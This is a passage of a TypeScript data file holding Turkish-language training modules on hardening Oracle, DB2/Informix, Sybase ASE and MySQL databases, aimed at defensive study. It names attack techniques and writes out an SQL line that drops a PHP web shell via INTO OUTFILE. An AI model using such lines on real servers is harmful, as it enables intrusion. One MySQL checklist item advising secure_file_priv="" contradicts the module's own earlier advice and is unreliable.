import type { CyberModuleExtended } from './types';

export const DB_DEFENSE_EXTENDED: Record<string, CyberModuleExtended> = {
  'dbdef-01-zafiyet-denetim': {
    analogyTitle: 'Her Veritabanı Motorunun Farklı Kilidini Aynı 6 Müfettiş İlkesiyle Denetlemek',
    analogyText:
      'Farklı markalarda arabaların motor düzeni değişik olsa da fren, yakıt sızıntısı, kapı kilidi ve kilometre sayacı denetimi aynı temel mühendislik kurallarına dayanır. Veritabanı güvenliğinde de tüm motorlarda (Oracle, MySQL, MSSQL, PostgreSQL) aynı 8 zafiyet sınıfı ve 6 denetim ilkesi geçerlidir.',
    whyItMatters:
      'Şirketlerin en değerli varlığı olan finans, müşteri ve kimlik verilerinin tamamı veritabanlarında yaşar; tek bir varsayılan hesap veya yamasız ağ servisi tüm kurumu düşürür.',
    page1DeepTheory: [
      'Veritabanı sunucularında keşfedilen güvenlik açıkları tarih boyunca **8 ana zafiyet sınıfında** toplanmıştır: (1) Varsayılan/zayıf kimlik bilgileri, (2) Kimlik doğrulama atlatma, (3) Yetki yükseltme (Privilege Escalation), (4) Dinleyici/ağ katmanı bellek taşmaları, (5) SQL enjeksiyonu içeren yerleşik saklı yordamlar, (6) İşletim sistemi komut çalıştırma köprüleri, (7) Şifresiz iletişim ve zayıf karma algoritmaları, (8) Hatalı dosya sistemi/ağ paylaşımları.',
      'Herhangi bir RDBMS denetlenirken **6 Temel Güvenlik Denetim İlkesi** izlenir: En az ayrıcalık (Least Privilege), ağ yüzeyi izolasyonu (yalnız uygulama sunucularına açık port), varsayılan hesap ve örnek veritabanlarının temizliği, düzenli yama yönetimi (CPU/Patch), değiştirilemez denetim loglaması (Auditing) ve şifreli taşıma/depolama (TLS + TDE).',
      'Özellikle uygulama hesaplarının veri tabanında `SYSDBA`, `sa` veya `SUPER` gibi tam yönetici rolüyle bağlanması en yaygın mimari hatadır; uygulama kullanıcısı yalnız kendi şemasındaki `SELECT/INSERT/UPDATE` işlemlerini yapabilmelidir.',
    ],
    page1SystemFlowSteps: [
      'Ağ ve hesap keşfi: Dinlenen veritabanı portları, aktif TLS durumu ve tüm varsayılan/yetkili hesaplar listelenir.',
      'Yetki ve fonksiyon denetimi: Uygulama hesaplarının gereksiz yönetici rolleri ve işletim sistemi komutuna erişen paketler/eklentiler incelenir.',
      'Sertleştirme ve izleme: Gereksiz paketler kapatılır, TDE/TLS açılır ve ayrıcalıklı işlemler merkezi SIEM loglarına bağlanır.',
    ],
    page2GlossaryRows: [
      {
        term: 'Least Privilege (En Az Yetki)',
        mechanismOrCommand: 'App Role != DBA / sa / postgres',
        howItWorksPlain: 'Uygulamanın veya bir analistin veri tabanında yalnız işinin gerektirdiği tablo ve işlemlere yetki alması ilkesidir.',
        defenseOrWarningNote: 'Web uygulamasının SQL açığı oluştuğunda DB yöneticisi haklarını kullanmasını engeller.',
      },
      {
        term: 'Saklı Yordam Enjeksiyonu',
        mechanismOrCommand: 'Dinamik SQL İçeren SP’ler',
        howItWorksPlain: 'Veri tabanı içindeki hazır bir fonksiyonun parametreleri temizlemeden metin birleştirerek `EXEC` etmesidir.',
        defenseOrWarningNote: 'Yüksek yetkili (Definer) paketler içinde dinamik SQL kullanımı mutlaka denetlenmelidir.',
      },
      {
        term: 'TDE & TLS (Aktarım/Bekleme)',
        mechanismOrCommand: 'Transparent Data Encryption + SSL',
        howItWorksPlain: 'TLS veritabanı ile uygulama arasındaki trafiği, TDE ise diskteki veri dosyaları ve yedekleri şifreler.',
        defenseOrWarningNote: 'Yedek diskler çalınsa bile TDE anahtarı olmadan okunamaz.',
      },
      {
        term: 'Denetim İzleri (Auditing)',
        mechanismOrCommand: 'DDL · Login · Privilege Logları',
        howItWorksPlain: 'Kim ne zaman bağlandı, hatalı parola girdi veya yetki değiştirdi bilgisini değiştirilemez biçimde kaydetmektir.',
        defenseOrWarningNote: 'Loglar doğrudan aynı sunucuda bırakılmayıp uzaktaki SIEM’e aktarılmalıdır.',
      },
    ],
    page2AttackVector: {
      title: 'Web Uygulamasını `sa` veya `postgres` Süper Kullanıcısıyla Bağlamak',
      explanation:
        'Geliştirici “yetki hatası çıkmasın” diyerek bağlantı dizesine en yetkili veritabanı kullanıcısını yazarsa, sitedeki tek bir SQL enjeksiyonu doğrudan sunucu işletim sistemini ele geçirir.',
      exampleScenario:
        'Bir arama kutusundaki SQL enjeksiyonunun uygulamanın `sa` yetkisi nedeniyle `xp_cmdshell` açıp tüm Windows sunucuyu düşürmesi.',
    },
    page2DefenseArchitecture: {
      title: '6 İlke Temelli DB Güvenlik Çerçevesi + İzole DB Alt Ağı',
      explanation:
        'Veritabanı internete kapalı özel alt ağda yaşar, yalnız TLS ile uygulama sunucularından bağlantı alır ve uygulama hesabı sıkı şema kısıtına sahiptir.',
      mitigationSummary:
        'Ayrı uygulama hesabı + izole DB subnet + TLS + yama + dışa aktarılan Audit Log.',
    },
    page2HardeningChecklist: [
      'Uygulama bağlantı dizelerinde ASLA `sa`, `SYS`, `root` veya `postgres` süper hesaplarını kullanma.',
      'Veritabanı portlarını yalnız uygulama sunucularının iç IP’lerine aç; genel internete tamamen kapat.',
      'Tüm bağlantıların şifreli TLS üzerinden kurulmasını zorunlu tut ve sertifikaları doğrula.',
      'Başarısız oturum denemelerini ve `GRANT`/`ALTER`/`DROP` değişikliklerini SIEM’e logla.',
    ],
    page3TerminalSummary:
      'Bu genel veritabanı denetim sorguları ve ağ kontrolleri açık DB soketlerini doğrulamayı, aşırı yetkili kullanıcı hesaplarını tespit etmeyi ve loglama durumunu görmeyi sağlar.',
    page3ExamAndInterviewQA: [
      {
        question: 'Uygulamanın kullandığı veritabanı kullanıcısından neden `DROP TABLE` ve `CREATE USER` yetkileri alınmalıdır?',
        answer:
          'Çünkü normal çalışan bir web uygulaması tablo silmez veya kullanıcı yaratmaz; bir SQL enjeksiyonu durumunda bu hakların olmaması hasarı ciddi biçimde sınırlar.',
      },
      {
        question: 'Veritabanı loglarını neden aynı sunucunun yerel diskinde bırakmak yerine uzaktaki bir sunucuya göndermeliyiz?',
        answer:
          'Saldırgan veritabanı sunucusuna tam erişim aldığında yerel diskteki izlerini silebilir; uzaktaki eklenebilir (Append-Only) SIEM sunucusunu silemez.',
      },
    ],
  },
  'dbdef-02-oracle-mimari-sertlestirme': {
    analogyTitle: 'Havaalanı Resepsiyonu (TNS Listener) ve Yetki Kartı (Definer vs Invoker) Modeli',
    analogyText:
      'Oracle’da `TNS Listener` (port 1521) havaalanının resepsiyonudur; kimlik sormadan gelen herkese kapıları yönetme izni (`ADMIN_RESTRICTIONS` kapalı) verilirse tüm bina tehlikeye girer. PL/SQL paketlerindeki `Definer` yetkisi ise sıradan bir yolcuya müdürün imzalı geçiş kartını ödünç vermeye benzer.',
    whyItMatters:
      'Kurumsal bankacılık ve büyük ölçekli sistemlerin kalbinde yer alan Oracle Database’te TNS Listener ve PL/SQL yetki ayrımı bilinmeden güvenlik sağlanamaz.',
    page1DeepTheory: [
      'Oracle mimarisi gelen bağlantıları karşılayan **TNS Listener (1521)** ve bellekte çalışan arka plan süreçlerinden (**PMON, SMON, DBWn, LGWR**) oluşur. Tarihsel olarak TNS Listener’a parola konmaması veya `ADMIN_RESTRICTIONS_LISTENER = ON` ayarının unutulması saldırganın uzaktan log yolunu değiştirip dosya yazdırmasına (`TNS Poisoning`) yol açabiliyordu.',
      'PL/SQL programlamada güvenlik açısından kritik bir ayrım vardır: **`AUTHID DEFINER`** (varsayılan) paket çalışırken paketi *yazan* yöneticinin (çoğunlukla SYS) yetkileriyle koşar; **`AUTHID CURRENT_USER` (Invoker)** ise yalnız komutu *çağıran* kullanıcının yetkisiyle çalışır. Varsayılan `PUBLIC` grubuna açık bırakılmış bir `Definer` paketindeki zafiyet anında DBA yetkisi verir.',
      'Ek olarak eski **OWA / PLSQL Gateway**, varsayılan sistem şifreleri (`SCOTT`, `DBSNMP`, `OUTLN`), `UTL_FILE` / `UTL_HTTP` gibi işletim sistemi ve ağ erişimli paketlerin `PUBLIC` rolünden geri alınması (`REVOKE`) ve `AUD$`/`Unified Auditing` açılması şarttır.',
    ],
    page1SystemFlowSteps: [
      'TNS Listener kilidi: `listener.ora` içine `ADMIN_RESTRICTIONS_LISTENER=ON` eklenir, uzaktan dinleyici kaydı (`COST / Valid Node Checking`) sınırlandırılır.',
      'PUBLIC yetki temizliği: `UTL_FILE`, `UTL_HTTP`, `UTL_TCP`, `DBMS_LDAP` ve `DBMS_SQL` paketlerinin `PUBLIC` erişimi iptal edilir.',
      'Kimlik ve denetim: Varsayılan hesaplar kilitlenir, güçlü parola profili (`ORA12C_VERIFY_FUNCTION`) ve `Unified Auditing` aktifleştirilir.',
    ],
    page2GlossaryRows: [
      {
        term: 'TNS Listener & COST',
        mechanismOrCommand: 'ADMIN_RESTRICTIONS_LISTENER=ON',
        howItWorksPlain: '1521 portundan bağlantıları veritabanı örneklerine yönlendiren servistir; sıkılaştırılmazsa TNS Poisoning saldırısına açık kalır.',
        defenseOrWarningNote: '`listener.ora` ve `sqlnet.ora` IP kontrolü (`TCP.VALIDNODE_CHECKING=YES`) eklenmelidir.',
      },
      {
        term: 'Definer vs Invoker (AUTHID)',
        mechanismOrCommand: 'AUTHID CURRENT_USER',
        howItWorksPlain: 'Saklı prosedürün kendi sahibinin mi (Definer) yoksa onu çalıştıran düşük yetkili kullanıcının mı (Invoker) haklarıyla çalışacağını belirler.',
        defenseOrWarningNote: 'Özel yazılan paketlerde gerekmedikçe `CURRENT_USER` tercih edilmelidir.',
      },
      {
        term: 'PUBLIC Rolü Tehlikeli Paketleri',
        mechanismOrCommand: 'UTL_FILE · UTL_HTTP · DBMS_XMLGEN',
        howItWorksPlain: 'Oracle kurulumunda tüm kullanıcıların otomatik dahil olduğu `PUBLIC` rolüne verilen dosya, ağ ve Java erişim paketleridir.',
        defenseOrWarningNote: 'Gereksiz tüm `PUBLIC` execute yetkileri `REVOKE` edilmelidir.',
      },
      {
        term: 'Unified Auditing',
        mechanismOrCommand: 'CREATE AUDIT POLICY',
        howItWorksPlain: 'Oracle’ın tüm bağlantı, rol değişimi ve kritik tablo erişimlerini tek ve yüksek hızlı birleşik denetim izinde toplamasıdır.',
        defenseOrWarningNote: 'Eski `AUD$` tablosu yerine modern sürümlerde Unified Auditing kullanılmalıdır.',
      },
    ],
    page2AttackVector: {
      title: 'TNS Poisoning ve `PUBLIC` Yetkili Paket Üzerinden DBA Olma',
      explanation:
        'İstemci ağında `COST` (Class of Secure Transport) koruması yoksa sahte bir örnek TNS Listener’a kaydolup trafiği yönlendirebilir; ayrıca `PUBLIC` grubuna açık bir paketteki enjeksiyon SYS yetkisiyle çalışabilir.',
      exampleScenario:
        'Varsayılan `UTL_HTTP` yetkisi kapatılmadığı için düşük yetkili bir SQL rapor kullanıcısının sunucudan iç ağa SSRF istekleri göndermesi.',
    },
    page2DefenseArchitecture: {
      title: 'TNS COST + TCP Valid Node + PUBLIC Paket Kısıtlaması + Unified Auditing',
      explanation:
        'Listener yalnız yetkili IP’lerden güvenli taşıma kabul eder; tehlikeli `UTL_*` paketleri yalnızca onaylı şemalara verilir; kritik sistem hesapları kilitlenir.',
      mitigationSummary:
        'listener.ora kilitleri + PUBLIC paket iptali + TCP.VALIDNODE_CHECKING + Unified Audit.',
    },
    page2HardeningChecklist: [
      '`listener.ora` dosyasında `ADMIN_RESTRICTIONS_LISTENER = ON` ve TNS COST kurallarını uygula.',
      '`sqlnet.ora` içinde `TCP.VALIDNODE_CHECKING = YES` ile yalnız uygulama sunucularına izin ver.',
      '`UTL_FILE`, `UTL_HTTP`, `UTL_TCP`, `UTL_SMTP` ve `DBMS_LOB` paketlerinin `PUBLIC` yürütme yetkisini kaldır.',
      'Kullanılmayan tüm varsayılan hesapları (`ACCOUNT LOCK`) kilitle ve Oracle CPU yamalarını düzenli geç.',
    ],
    page3TerminalSummary:
      'Bu SQL ve `listener.ora` denetim adımları açık `PUBLIC` yetkilerini sorgulamayı, kilitlenmemiş varsayılan hesapları görmeyi ve Listener kısıtlamasını doğrulamayı gösterir.',
    page3ExamAndInterviewQA: [
      {
        question: 'Oracle’da bir saklı yordam yazarken `AUTHID CURRENT_USER` kullanmak ne sağlar?',
        answer:
          'Prosedürü çağıran kullanıcının yalnızca kendi sahip olduğu haklarla çalışmasını sağlayarak, olası bir SQL enjeksiyonunda paket sahibinin (DBA/SYS) yetkilerinin suistimal edilmesini engeller.',
      },
      {
        question: '`sqlnet.ora` içindeki `TCP.VALIDNODE_CHECKING` ayarı ne işe yarar?',
        answer:
          'Veritabanı Listener servisine gelen bağlantılarda kaynak IP adresini beyaz listeye (`TCP.INVITED_NODES`) göre kontrol edip yabancı istemcileri uygulama katmanına bile sokmadan reddeder.',
      },
    ],
  },
  'dbdef-03-db2-informix-guvenligi': {
    analogyTitle: 'Büyük Kurum Ana Bilgisayarı (Mainframe) ile Şube Sunucusunun Ortak İskeleti',
    analogyText:
      'IBM DB2 ve Informix özellikle havayolu, bankacılık ve sigorta gibi dev ana sistemlerde yıllardır kesintisiz çalışır. Güçleri kadar tarihi mimari farkları (DRDA, EBCDIC karakter dönüşümü, DAS yöneticisi, Informix CSM) iyi tanınmazsa eski kapılar açık kalır.',
    whyItMatters:
      'Finansal çekirdek sistemlerde hâlâ yaygın çalışan DB2 ve Informix altyapılarını denetleyebilmek kıdemli güvenlik mühendislerinin ayırt edici becerisidir.',
    page1DeepTheory: [
      '**IBM DB2** işletim sisteminin kimlik doğrulama mekanizmasını (`OS Authentication`) temel alır ve istemcilerle **DRDA (Distributed Relational Database Architecture)** protokolü üzerinden konuşur (ana bilgisayar tarafında **EBCDIC** karakter kodlaması filtre atlatma riskine karşı dikkate alınmalıdır). Yönetim aracı olan **DAS (DB2 Administration Server)** uzak yönetim portlarını açtığı için modern kurulumlarda devre dışı bırakılmalı ve `AUTHENTICATION = SERVER_ENCRYPT` zorunlu tutulmalıdır.',
      'DB2’de en yaygın zafiyet alanı `PUBLIC` grubuna açık bırakılan varsayılan yetkilendirmeler ve dosya/komut erişimi sağlayan sistem prosedürleridir (`ADMIN_CMD`, `DB2AUTH`, `SYSADM/DBADM` ayrımı). Ayrıca hata ayıklama dökümleri ve tanı günlükleri hassas veri sızdırabilir.',
      '**IBM Informix** tarafında ise güvenilir sunucu listesi (`hosts.equiv` / `.rhosts` benzeri `REMOTE_SERVER_CFG`), iletişim destek modülleri (**CSM — Communication Support Modules** ile şifreleme), yönetici araçları ve paylaşımlı bellek dökümü (**DUMPSHMEM**) ayarları kritik inceleme noktalarıdır.',
    ],
    page1SystemFlowSteps: [
      'Kimlik ve iletişim sertleştirme: DB2’de `SERVER_ENCRYPT` veya SSL aktif edilir, Informix’te TLS/CSM şifrelemesi devreye alınır.',
      'Yönetim yüzeyi daraltma: DB2 DAS servisi ve güvenli olmayan uzak güven dosyaları (`.rhosts`) kaldırılır; `PUBLIC` izinleri daraltılır.',
      'Bellek ve döküm güvenliği: Informix `DUMPSHMEM` ve DB2 tanı döküm dizinleri şifreli/kısıtlı yetkiyle sınırlandırılır.',
    ],
    page2GlossaryRows: [
      {
        term: 'DRDA & EBCDIC Dönüşümü',
        mechanismOrCommand: 'DB2 Ağ Protokolü (50000)',
        howItWorksPlain: 'İstemciler ile DB2 sunucusu arasında veri taşıyan standart protokoldür; mainframe ortamlarında ASCII–EBCDIC çevrimine dikkat edilir.',
        defenseOrWarningNote: 'WAF veya denetim kuralları karakter kodlama farklarıyla atlatılamayacak şekilde yazılmalıdır.',
      },
      {
        term: 'DB2 DAS & SERVER_ENCRYPT',
        mechanismOrCommand: 'db2 update dbm cfg using AUTHENTICATION',
        howItWorksPlain: 'Parolaların ağ üzerinden düz metin gitmesini önleyip şifreli veya TLS sertifikalı kimlik doğrulamayı zorunlu tutar.',
        defenseOrWarningNote: '`CLIENT` doğrulama moduna güvenmeyip `SERVER_ENCRYPT` + TLS kullanın.',
      },
      {
        term: 'Informix CSM',
        mechanismOrCommand: 'Communication Support Module',
        howItWorksPlain: 'Informix istemci ve sunucu trafiğini ağda şifreleyen modül katmanıdır.',
        defenseOrWarningNote: 'Şifresiz `sqlhosts` bağlantıları kapalı ağ dışında kesinlikle bırakılmamalıdır.',
      },
      {
        term: 'DUMPSHMEM Riski',
        mechanismOrCommand: 'Paylaşımlı Bellek Dökümü',
        howItWorksPlain: 'Hata anında sunucu RAM’indeki verileri diske yazan ayardır; kısıtlanmazsa bellek içindeki hassas kayıtlar okunabilir.',
        defenseOrWarningNote: 'Döküm izinleri yalnız `informix` sahibiyle sınırlanmalı ve üretimde minimum tutulmalıdır.',
      },
    ],
    page2AttackVector: {
      title: '`AUTHENTICATION = CLIENT` veya Açık `.rhosts` Güveni ile Kimlik Atlatma',
      explanation:
        'DB2 istemci tarafı doğrulamaya ayarlıysa veya Informix’te güvenilen uzak makine yapılandırması gevşekse, ağdaki başka bir makine kendi lokal kullanıcısını yönetici gibi tanıtabilir.',
      exampleScenario:
        'Bir test alt ağından parola sormadan güvenilen host listesi üzerinden üretim Informix örneğine erişilmesi.',
    },
    page2DefenseArchitecture: {
      title: 'SERVER_ENCRYPT + TLS + DAS Kapalı + Katı Bellek Döküm İzni',
      explanation:
        'Kimlik doğrulama kesinlikle sunucu tarafında şifreli/TLS ile yapılır, gereksiz yönetim servisleri durdurulur ve tanı dosyaları korunur.',
      mitigationSummary:
        'SERVER_ENCRYPT + TLS + sıfır .rhosts güveni + kısıtlı PUBLIC ve bellek dökümü.',
    },
    page2HardeningChecklist: [
      'DB2 `dbm cfg` içinde `AUTHENTICATION` değerini `SERVER_ENCRYPT` (tercihen TLS/SSL) yap.',
      'Eski DB2 Administration Server (DAS) servisini kullanılmıyorsa tamamen durdur ve kaldır.',
      'Informix `sqlhosts` yapılandırmasında şifreli CSM/TLS kullan ve `.rhosts` / `hosts.equiv` güvenini yasakla.',
      'Bellek dökümü (`DUMPSHMEM`) ve tanı dizinlerini yalnız DB yöneticisi okuyacak şekilde `600`/`700` iznine çek.',
    ],
    page3TerminalSummary:
      'Bu komutlar DB2 yönetici yapılandırmasını (`get dbm cfg`) denetlemeyi, yetki gruplarını listelemeyi ve Informix yapılandırma/döküm izinlerini incelemeyi gösterir.',
    page3ExamAndInterviewQA: [
      {
        question: 'DB2 yapısında `AUTHENTICATION = CLIENT` neden tehlikelidir?',
        answer:
          'Çünkü sunucu gelen kullanıcının gerçekten kim olduğunu kendisi doğrulamak yerine karşı tarafın “ben şu kullanıcıyım” beyanına güvenir; saldırgan kendi makinesinde aynı isimde hesap açarak içeri girebilir.',
      },
      {
        question: 'Informix sunucularında `DUMPSHMEM` dosyaları neden güvenlik açısından denetlenmelidir?',
        answer:
          'Çökme anında paylaşımlı bellekte o an işlenen tüm açık sorgular, müşteri verileri ve oturum bilgileri bu döküm dosyasına yazılır; izinleri gevşekse bilgi sızıntısı olur.',
      },
    ],
  },
  'dbdef-04-sybase-ase-savunma': {
    analogyTitle: 'Sunucu İçine Konmuş Java Motoru ve Uzak Sunuculara Açılan Köprü (CIS)',
    analogyText:
      'Sybase ASE (SAP ASE) tıpkı Microsoft SQL Server ile ortak kökten (TDS protokolü) gelse de içinde yerleşik Java çalıştırma motoru (`Java-in-ASE`) ve başka sunuculara vekil tablolarla bağlanan `CIS` köprüsü barındırır; bu köprüler kilitlenmezse tüm ağa sıçrama tahtası olur.',
    whyItMatters:
      'Özellikle sermaye piyasaları, borsa ve büyük finans kurumlarında çalışan Sybase ASE sunucularının iç uzantıları klasik SQL denetimlerinden farklı özel kontroller gerektirir.',
    page1DeepTheory: [
      '**Sybase Adaptive Server Enterprise (ASE)** ağ iletişiminde **TDS (Tabular Data Stream)** protokolünü kullanır. Microsoft SQL Server ile tarihsel kökleri ortak olduğu için kimlik doğrulama, `sa` hesabı yönetimi ve Extended Stored Procedure (`xp_*`) riskleri benzerlik gösterir ancak Sybase’e özgü kritik katmanlar vardır.',
      'En kritik özgün risklerden ilki **`Java-in-ASE`**: Veritabanı içinde doğrudan Java sınıfları çalıştırabilme özelliği etkin ve izinleri gevşekse, yetkisiz bir kullanıcı Java `Runtime.exec()` üzerinden işletim sistemine erişmeye çalışabilir. İkincisi ise **`CIS (Component Integration Services)`** proxy tablolarıdır; uzak sunuculara şifresiz köprüler ve çift atlamalı kimlik riskleri doğurabilir.',
      'Sertleştirmede `enable java`, `xp_cmdshell context`, `allow password downgrade`, ağ SSL/TLS dinlemesi (`interfaces` dosyası `ssl` filtresi) ve `sp_audit` denetim ilkeleri mutlaka sıkılaştırılmalıdır.',
    ],
    page1SystemFlowSteps: [
      'TDS ve TLS kilitleme: `interfaces` dosyasında şifreli SSL bağlantı zorunlu tutulur ve parola düşürme (Downgrade) kapatılır.',
      'Java ve XP kısıtlama: Kullanılmıyorsa `enable java` ve `xp_cmdshell` kapatılır; gerekiyorsa `xp_cmdshell context` en düşük hakka çekilir.',
      'CIS ve Audit denetimi: Uzak sunucu bağlantıları (`sysservers`) ve `sp_audit` kuralları güvenlik politikasına bağlanır.',
    ],
    page2GlossaryRows: [
      {
        term: 'TDS (Tabular Data Stream)',
        mechanismOrCommand: 'Uygulama <-> ASE Akış Protokolü',
        howItWorksPlain: 'Sybase ASE ve MS SQL Server istemcilerinin sunucuyla sorgu ve sonuç kümesi alışverişi yaptığı ağ protokolüdür.',
        defenseOrWarningNote: 'Şifresiz TDS kimlik bilgisi ve sorguları ağda açık taşır; SSL/TLS şarttır.',
      },
      {
        term: 'Java-in-ASE',
        mechanismOrCommand: 'sp_configure "enable java", 0',
        howItWorksPlain: 'Veritabanı motorunun doğrudan SQL içinden Java sınıfları ve metotları çalıştırmasını sağlayan özelliktir.',
        defenseOrWarningNote: 'İş gereksinimi yoksa tamamen kapalı (0) tutulmalıdır.',
      },
      {
        term: 'CIS (Proxy Tabloları)',
        mechanismOrCommand: 'sp_configure "enable cis"',
        howItWorksPlain: 'Sybase içindeki bir tablonun gerçekte başka bir uzak DB sunucusundaki veriyi okuyup yazmasına olanak tanır.',
        defenseOrWarningNote: 'Sızma hâlinde yatay geçiş (Pivot) köprüsü olarak kullanılabileceğinden sınırlandırılmalıdır.',
      },
      {
        term: 'xp_cmdshell context',
        mechanismOrCommand: 'İşletim Sistemi Yetki Bağlamı',
        howItWorksPlain: 'Harici genişletilmiş prosedürlerin OS üzerinde hangi kullanıcı hakkıyla çalıştırılacağını belirler.',
        defenseOrWarningNote: 'Varsayılan `1` ayarı en az yetkili OS bağlamını zorlar; mümkünse `xp_cmdshell` tamamen yasaklanmalıdır.',
      },
    ],
    page2AttackVector: {
      title: 'Açık `Java-in-ASE` veya Kısıtlanmamış `CIS` Üzerinden Yanal Geçiş',
      explanation:
        'Bir saldırgan düşük ayrıcalıklı SQL erişiminden sonra eğer yönetici `Java-in-ASE` veya `xp_cmdshell` erişimini kapatmamışsa işletim sistemi kabuğuna düşer ya da CIS proxy tablolarıyla başka veritabanlarına sıçrar.',
      exampleScenario:
        'Geliştirme/test için açılan CIS uzak sunucu bağlantısının şifreleriyle canlı veri tabanına köprü kurulması.',
    },
    page2DefenseArchitecture: {
      title: 'SSL’li TDS + Kapalı Java/XP + Kısıtlı CIS + sp_audit',
      explanation:
        'İhtiyaç dışı tüm sistem özellikleri `sp_configure` ile 0’a çekilir, parola karmaşıklığı ve kilitleme politikaları açılır ve denetim izleri merkezi olarak izlenir.',
      mitigationSummary:
        'TLS’li TDS + enable java=0 + minimum xp_cmdshell + sp_audit.',
    },
    page2HardeningChecklist: [
      'Gerekli değilse `sp_configure "enable java", 0` ve `xp_cmdshell` yetkilerini kapat.',
      '`net password encryption reqd` ayarını 1 yaparak düz metin parola gönderimini yasakla.',
      'Uzak CIS sunucu (`sysservers`) tanımlarını ve ayrıcalıklarını denetle.',
      '`sp_audit` ile başarısız girişleri, `sa_role` kullanımını ve şema değişikliklerini kaydet.',
    ],
    page3TerminalSummary:
      'Bu `isql` / `sp_configure` denetim sorguları Sybase ASE üzerinde Java, şifreli parola, CIS ve rol dağılım ayarlarını tek seferde doğrulamayı gösterir.',
    page3ExamAndInterviewQA: [
      {
        question: 'Sybase ASE ve Microsoft SQL Server arasında ağ protokolü açısından nasıl bir tarihi bağ vardır?',
        answer:
          'Her iki veritabanı motoru da ortak tarihi köken nedeniyle iletişimde TDS (Tabular Data Stream) protokolünü paylaşır.',
      },
      {
        question: '`net password encryption reqd` ayarı kapatıldığında ne tür bir risk oluşur?',
        answer:
          'İstemciler sunucuya bağlanırken parolayı şifrelemeden açık metin (Cleartext) olarak gönderebilir ve ağ dinleyicileri parolayı doğrudan okuyabilir.',
      },
    ],
  },
  'dbdef-05-mysql-mimari-sertlestirme': {
    analogyTitle: 'Dosya Sistemine Doğrudan Yazabilen Bir Kütüphane Görevlisini Kısıtlamak',
    analogyText:
      'MySQL basitliği nedeniyle web dünyasının en sevilen motorudur; ancak uygulama kullanıcısına `FILE` yetkisi verirseniz SQL içinden sunucunun `/etc/passwd` dosyasını okumasına veya web klasörüne `.php` kabuğu (`INTO OUTFILE`) yazmasına izin vermiş olursunuz.',
    whyItMatters:
      'Web uygulamalarının büyük bölümü MySQL/MariaDB üzerinde çalışır; `File_priv`, `secure_file_priv`, `UDF` ve `caching_sha2_password` ayarları bilmeden güvenli kurulum yapılamaz.',
    page1DeepTheory: [
      'MySQL veri dizininde (`/var/lib/mysql`) her veritabanı bir klasördür ve **InnoDB** (satır düzeyinde kilitleme, ACID işlem desteği, varsayılan modern motor) ile **MyISAM** (eski, tablo kilitlemeli, `.MYD/.MYI`) dosyaları tutulur. Üretim sistemlerinde veri bütünlüğü için daima InnoDB tercih edilir.',
      'Kimlik doğrulama tarihi önemli bir evrim geçirmiştir: Eski `mysql_native_password` (çift SHA-1) yerine modern MySQL 8+ sürümlerinde tuzlu ve çok turlu **caching_sha2_password** varsayılan gelmektedir. Ayrıca `mysql_secure_installation` ile anonim kullanıcılar, `test` veritabanı ve uzaktan `root` girişi mutlaka kaldırılmalıdır.',
      'En kritik zafiyet noktaları **`File_priv`** (sunucu diskinden `LOAD_FILE()` ile okuma ve `INTO OUTFILE` ile diske PHP web shell yazma), **UDF (User-Defined Functions)** eklenti dizini suistimali ve **`local_infile`** (istemci makineden keyfi dosya okutma) ayarlarıdır.',
    ],
    page1SystemFlowSteps: [
      'Kurulum temizliği: Anonim hesaplar, uzak `root` ve `test` şeması silinir; tüm kullanıcılar `caching_sha2_password` ile oluşturulur.',
      'Dosya ve ağ kilitleme: `my.cnf` içinde `bind-address = 127.0.0.1`, `local_infile = OFF`, `secure_file_priv = NULL` (veya tek güvenli dizin) set edilir.',
      'Yetki ve TLS: Uygulama kullanıcısında `FILE`, `SUPER`, `GRANT OPTION` hakları yasaklanır ve bağlantılar TLS 1.2+ ile şifrelenir.',
    ],
    page2GlossaryRows: [
      {
        term: 'INTO OUTFILE & LOAD_FILE()',
        mechanismOrCommand: 'File_priv + secure_file_priv',
        howItWorksPlain: 'SQL sorgusuyla sunucu diskinden dosya okumayı veya sunucu diskine yeni dosya yazmayı sağlayan tehlikeli ayrıcalıktır.',
        defenseOrWarningNote: 'Uygulama kullanıcılarına `FILE` yetkisi verilmemeli, `secure_file_priv` kısıtlanmalıdır.',
      },
      {
        term: 'local_infile = OFF',
        mechanismOrCommand: 'Rogue MySQL Server Koruması',
        howItWorksPlain: 'Sunucunun istemciden keyfi yerel dosya okumasını talep edebilme özelliğini kapatır.',
        defenseOrWarningNote: 'Özellikle başka sunuculara bağlanan uygulamalarda mutlaka kapatılmalıdır.',
      },
      {
        term: 'caching_sha2_password',
        mechanismOrCommand: 'Tuzlu SHA-256 Parola Eklentisi',
        howItWorksPlain: 'Eski zayıf `mysql_native_password` yerine güçlü tuzlama ve hızlı önbellekleme sunan güncel doğrulama yöntemidir.',
        defenseOrWarningNote: 'TLS ile birlikte kullanıldığında ağ dinlemesine karşı dirençlidir.',
      },
      {
        term: 'UDF (Kullanıcı Tanımlı Fonksiyon)',
        mechanismOrCommand: 'plugin_dir Kısıtlaması',
        howItWorksPlain: 'MySQL motoruna C/C++ ile derlenmiş `.so` / `.dll` kütüphanesi yükleyip sistem komutu çalıştırabilen genişletmedir.',
        defenseOrWarningNote: '`plugin_dir` yalnız root tarafından yazılabilir olmalı ve SQL kullanıcısının yazma hakkı bulunmamalıdır.',
      },
    ],
    page2AttackVector: {
      title: 'SQL Enjeksiyonu + `File_priv` ile Web Klasörüne PHP Arka Kapı Yazma',
      explanation:
        'Bir web sitesinde SQL enjeksiyonu varken veritabanı kullanıcısının `FILE` hakkı açıksa ve `secure_file_priv` boş bırakılmışsa saldırgan `SELECT "<?php ... ?>" INTO OUTFILE "/var/www/html/shell.php"` yazıp uzaktan komut çalıştırabilir.',
      exampleScenario:
        'Varsayılan yüksek yetkili kullanıcıyla çalışan bir PHP portalının SQL açığı yüzünden 2 saniyede sunucunun tamamının düşürülmesi.',
    },
    page2DefenseArchitecture: {
      title: 'Sıkılaştırılmış `my.cnf` + `FILE` Yetkisiz Şema Kullanıcısı + TLS',
      explanation:
        'Disk okuma/yazma ve uzak root tamamen kapatılır; MySQL yalnız yerel soket/uygulama alt ağından TLS ile bağlanır ve uygulama kullanıcısı yalnız kendi tablosuna erişir.',
      mitigationSummary:
        'secure_file_priv + local_infile=OFF + File_priv yasak + bind-address/TLS.',
    },
    page2HardeningChecklist: [
      'Kurulum sonrası hemen `mysql_secure_installation` çalıştır ve `root@%` uzak girişini sil.',
      '`/etc/mysql/my.cnf` dosyasında `local_infile=0`, `symbolic-links=0` ve `secure_file_priv=""` (veya `/dev/null`) ayarla.',
      'Hiçbir web/API kullanıcısına `FILE`, `SUPER`, `SHUTDOWN` veya `PROCESS` yetkisi verme.',
